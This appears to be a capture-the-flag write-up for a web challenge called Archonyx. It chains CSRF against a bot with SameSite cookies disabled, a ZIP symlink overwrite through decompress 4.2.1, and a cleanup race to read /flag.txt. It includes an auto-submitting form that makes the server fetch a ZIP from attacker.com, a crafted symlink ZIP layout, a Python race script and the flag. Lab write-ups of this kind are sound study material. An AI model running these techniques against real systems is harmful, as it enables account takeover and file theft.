# Archonyx

## Category
Web

## Summary
Express 5 + EJS 6 convoy ledger application with a Puppeteer bot. The exploit chains three vulnerabilities: (1) the bot Chrome has SameSite cookies disabled (`--disable-features=SameSiteByDefaultCookies`), enabling CSRF from an attacker's page; (2) the `decompress` npm package version 4.2.1 follows symlinks inside ZIP files, allowing a crafted ZIP to overwrite the application database (`db.json`); (3) the async cleanup of extracted files creates a race window where a symlink to `/flag.txt` can be read before deletion.

## Architecture
- **Express 5** web server with **EJS 6** templates
- **SQLite** database stored as `db.json` flat file
- **Puppeteer bot** that visits reported URLs (with SameSite cookies disabled)
- File upload and extraction via `decompress` package (ZIP extraction)

## Vulnerability Chain

### Vulnerability 1 — Disabled SameSite Cookies
The Puppeteer bot is launched with:
```javascript
const browser = await puppeteer.launch({
  args: ['--disable-features=SameSiteByDefaultCookies']
});
```

This means the bot's session cookies are **sent on cross-site requests** (GET and POST). An attacker can host a page that auto-submits a form to the Archonyx origin, and the bot's browser will include its session cookie.

### Vulnerability 2 — ZIP Symlink Overwrite
The `/api/fetch` endpoint downloads a ZIP from a URL and extracts it with `decompress` 4.2.1. This version of `decompress` follows symbolic links during extraction. A crafted ZIP containing:
1. A symlink entry `db.json → /app/data/db.json`
2. A real `db.json` file with attacker-controlled content

When extracted, the symlink is created first, then the real `db.json` overwrites through the symlink to modify the application's actual database. The attacker's `db.json` adds a new `ledgermaster` user with known credentials.

### Vulnerability 3 — Race Condition in Cleanup
After extraction, `validateExtractedFiles()` runs asynchronously and deletes non-image files (including symlinks). However, extraction and cleanup are not atomic. By crafting a ZIP with many dummy PNG files before the symlink, the cleanup is delayed. A concurrent GET to `/api/cargo/<symlink>/raw` can read the symlink target before it is deleted.

## Steps

### Step 1 — Set Up Redirector
Host a PHP/Node redirector on a public tunnel (e.g., localhost.run):
```php
<?php
header('Location: ' . $_GET['url']);
?>
```
The tunnel URL will be submitted to the bot.

### Step 2 — CSRF to Overwrite Database
Create an HTML page that auto-submits a form to `http://127.0.0.1:1337/api/fetch`:
```html
<form method="POST" action="http://127.0.0.1:1337/api/fetch">
  <input name="url" value="https://attacker.com/malicious.zip">
</form>
<script>document.forms[0].submit()</script>
```

The malicious ZIP structure:
```
db.json → /app/data/db.json  (symlink)
db.json                      (real file with {"users":[{"username":"ledgermaster","password":"pwned","role":"ledgermaster"}]})
```

Submit the tunnel URL to `/report` → bot visits it → form auto-submits → ZIP downloaded and extracted → `db.json` is symlink-overwritten.

### Step 3 — Login as Ledgermaster
Log in with `ledgermaster:pwned`. This role can approve new ledger entries.

### Step 4 — Race the Symlink Read
1. Approve a fresh broker role account
2. Log in as the broker
3. Trigger `/api/fetch` with a race-condition ZIP:
   - 50 dummy PNG files (to slow async cleanup)
   - A symlink `flag.txt → /flag.txt`
4. Immediately (in parallel) poll `/api/cargo/flag.txt/raw`
5. The cleanup runs asynchronously — if the GET arrives before `flag.txt` symlink is deleted, the server follows the symlink and returns the contents of `/flag.txt`

```python
import threading, requests, zipfile, io

def build_race_zip():
    z = zipfile.ZipFile(io.BytesIO(), 'w')
    for i in range(50):
        z.writestr(f"dummy{i}.png", b"fake_png_data")
    zinfo = zipfile.ZipInfo("flag.txt")
    zinfo.external_attr = 0o120777 << 16  # symlink
    z.writestr(zinfo, "/flag.txt")
    return z

# Thread 1: trigger fetch
def trigger():
    requests.post(f"{target}/api/fetch", json={"url": zip_url})

# Thread 2: race to read
def race():
    for _ in range(100):
        r = requests.get(f"{target}/api/cargo/flag.txt/raw")
        if r.status_code == 200 and "HTB{" in r.text:
            return r.text
```

## Reproduce
```bash
cd /home/kali/Documents/CNCC-2026/HTB_CTF/Web/Archonyx/Archonyx
# Start tunnel:
ssh -R 80:localhost:8123 nokey@localhost.run
# In another terminal:
python3 solve.py --target http://TARGET:PORT --tunnel <tunnel_url>
```

## Flag
```text
HTB{wh4t_th3_l3dg3r_cl34rs_th3_c04st_b3l13v3s_603d46011796da450a2e612126616d29}
```
